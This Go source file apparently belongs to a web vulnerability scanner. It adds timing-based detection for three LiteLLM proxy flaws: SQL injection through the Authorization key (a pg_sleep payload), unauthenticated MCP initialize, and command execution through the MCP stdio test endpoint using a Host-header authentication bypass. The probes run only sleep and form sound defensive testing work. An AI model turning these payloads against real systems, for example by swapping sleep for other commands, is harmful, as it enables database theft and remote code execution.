package apps

import (
	"bytes"
	"context"
	"fmt"
	"net/http"
	"net/url"
	"strings"
	"time"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/httpx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(LiteLLM{}) }

const (
	ruleLiteLLMKeySQLi  = "app.litellm.cve-2026-42208"
	ruleLiteLLMMCPAuth  = "app.litellm.cve-2026-59822"
	ruleLiteLLMMCPStdio = "app.litellm.cve-2026-42271"
)

// LiteLLM checks LiteLLM's proxy for three flaws CISA lists as exploited,
// on LiteLLM (its OpenAPI title):
//
//   - CVE-2026-42208 (1.81.16 up to 1.83.7): a key in the Authorization
//     header that doesn't start with sk- (sk- keys are hashed first) is
//     written into the SQL that looks keys up, so anyone reads and changes
//     the proxy's database (its keys, and the provider credentials it
//     holds). It posts /chat/completions with a key that closes the quote
//     and calls pg_sleep(n) (Postgres, which the proxy requires for keys):
//     the 401 delayed as asked (inject.ConfirmDelay: a 0 control, the delay
//     doubled). Nothing is read or written.
//   - CVE-2026-59822 (before 1.84.0): the MCP endpoint, /mcp/, falls back
//     to an empty identity when a key fails to validate, so anyone reaches
//     the MCP servers the proxy fronts. It sends an MCP initialize with a
//     random key: an initialize result is the finding. A read.
//   - CVE-2026-42271 (1.74.2 up to 1.83.7): the MCP stdio test endpoint,
//     /mcp-rest/test/connection, spawns the command a server configuration
//     names, for any key; Starlette's BadHost (CVE-2026-48710: a Host
//     header holding "/?" makes request.url's path "/", a public route
//     LiteLLM lets through) takes the key away. It posts a stdio
//     configuration whose command is sleep n with that Host header: the
//     answer delayed as asked (inject.ConfirmDelay) is the finding. The
//     command is sleep, nothing else.
type LiteLLM struct{}

func (LiteLLM) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.litellm",
		Name: "LiteLLM proxy key SQL injection, MCP authentication and stdio test (CVE-2026-42208, CVE-2026-59822, CVE-2026-42271)",
		Description: "On LiteLLM's proxy, sends a key that calls pg_sleep(n) in the key lookup's SQL, an MCP initialize with a " +
			"random key, and (with a Host header past its authentication) an MCP stdio test whose command is sleep n: answers " +
			"delayed as asked, or initialized, mean anyone reads its database, reaches its MCP servers, or runs commands.",
		Phase:         engine.PhaseActive,
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "litellm", "ai", "sqli"},
		Rules:         []string{ruleLiteLLMKeySQLi, ruleLiteLLMMCPAuth, ruleLiteLLMMCPStdio},
	}
}

func (LiteLLM) Run(ctx context.Context, env *engine.Env) error {
	spec, err := env.HTTP.Get(ctx, env.Target.ResolveReference(&url.URL{Path: "/openapi.json"}).String())
	if err != nil || spec.Response.StatusCode != http.StatusOK || !bytes.Contains(spec.Body, []byte(`"title":"LiteLLM API"`)) {
		return nil
	}
	liteLLMKeySQLi(ctx, env)
	liteLLMMCPAuth(ctx, env)
	liteLLMMCPStdio(ctx, env)
	return nil
}

func liteLLMKeySQLi(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/chat/completions"}).String()
	key := func(secs int) string {
		return fmt.Sprintf("yawast' || (SELECT pg_sleep(%d)) || '", secs)
	}
	var last *httpx.Exchange
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint,
			strings.NewReader(`{"model":"yawast","messages":[{"role":"user","content":"yawast"}]}`))
		if err != nil {
			return 0, err
		}
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Authorization", "Bearer "+key(secs))
		ex, err := env.HTTP.Do(req)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return
	}
	ev := last.Evidence()
	ev.Payload = "Authorization: Bearer " + key(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "shown": fmt.Sprintf("a key that isn't an sk- key went "+
		"into the key lookup's SQL as written: pg_sleep delayed the answer as asked (%v, with controls and the delay doubled)", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleLiteLLMKeySQLi, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "Authorization", ParameterIn: string(inject.LocHeader)},
		Evidence: ev})
}

// liteLLMMCPAuth sends /mcp/ an MCP initialize with a random key.
func liteLLMMCPAuth(ctx context.Context, env *engine.Env) {
	endpoint := env.Target.ResolveReference(&url.URL{Path: "/mcp/"}).String()
	const initialize = `{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2025-03-26",` +
		`"capabilities":{},"clientInfo":{"name":"yawast","version":"1"}}}`
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, endpoint, strings.NewReader(initialize))
	if err != nil {
		return
	}
	key := "sk-yawast" + strings.ToLower(inject.Token(16))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Accept", "application/json, text/event-stream")
	req.Header.Set("Authorization", "Bearer "+key)
	ex, err := env.HTTP.Do(req)
	if err != nil || ex.Response.StatusCode != http.StatusOK || !bytes.Contains(ex.Body, []byte(`"protocolVersion"`)) ||
		!bytes.Contains(ex.Body, []byte(`"result"`)) {
		return
	}
	ev := ex.Evidence()
	ev.Payload = "Authorization: Bearer " + key + "\n" + initialize
	ev.Highlight = `"protocolVersion"`
	ev.Data = map[string]string{"shown": "the MCP endpoint answered an initialize sent with a key that doesn't exist: a key that " +
		"fails to validate falls back to an empty identity, and anyone reaches the MCP servers the proxy fronts"}
	env.Emit(finding.Finding{RuleID: ruleLiteLLMMCPAuth, Confidence: finding.ConfidenceCertain,
		Location: finding.Location{URL: endpoint, Method: http.MethodPost, Parameter: "Authorization", ParameterIn: string(inject.LocHeader)},
		Evidence: ev})
}

// liteLLMMCPStdio posts the MCP stdio test endpoint a configuration whose
// command is sleep n, with a Host header that ends in "/?" (Starlette's
// BadHost), timed.
func liteLLMMCPStdio(ctx context.Context, env *engine.Env) {
	const path = "/mcp-rest/test/connection"
	host := env.Target.Host + "/?yw="
	body := func(secs int) string {
		return fmt.Sprintf(`{"server_id":"yawast","server_name":"yawast","transport":"stdio","command":"sleep","args":["%d"]}`, secs)
	}
	u := env.Target.ResolveReference(&url.URL{Path: path})
	var last *httpx.Exchange
	res, ok, err := inject.ConfirmDelay(ctx, env.Settings.TimeDelay, func(ctx context.Context, secs int) (time.Duration, error) {
		b := body(secs)
		raw := "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\nUser-Agent: " + env.HTTP.UserAgent() +
			"\r\nContent-Type: application/json\r\nContent-Length: " + fmt.Sprint(len(b)) + "\r\nConnection: close\r\n\r\n" + b
		req, err := http.NewRequestWithContext(ctx, http.MethodPost, u.String(), strings.NewReader(b))
		if err != nil {
			return 0, err
		}
		req.Header.Set("Host", host)
		ex, err := env.HTTP.SendRaw(ctx, env.Target, []byte(raw), req)
		if err != nil {
			return 0, err
		}
		if secs > 0 && last == nil {
			last = ex
		}
		return ex.Duration, nil
	})
	if err != nil || !ok || last == nil {
		return
	}
	ev := last.Evidence()
	ev.Payload = "Host: " + host + "\n" + body(res.Seconds)
	ev.Data = map[string]string{"timings": fmt.Sprint(res.Observed), "shown": fmt.Sprintf("the MCP stdio test endpoint ran the "+
		"configuration's command (sleep), without a key: Starlette took the Host header's \"/\" for the path, a public route, "+
		"and the answer was delayed as asked (%v, with controls and the delay doubled)", res.Observed)}
	env.Emit(finding.Finding{RuleID: ruleLiteLLMMCPStdio, Confidence: finding.ConfidenceFirm,
		Location: finding.Location{URL: u.String(), Method: http.MethodPost, Parameter: "command", ParameterIn: "body"}, Evidence: ev})
}
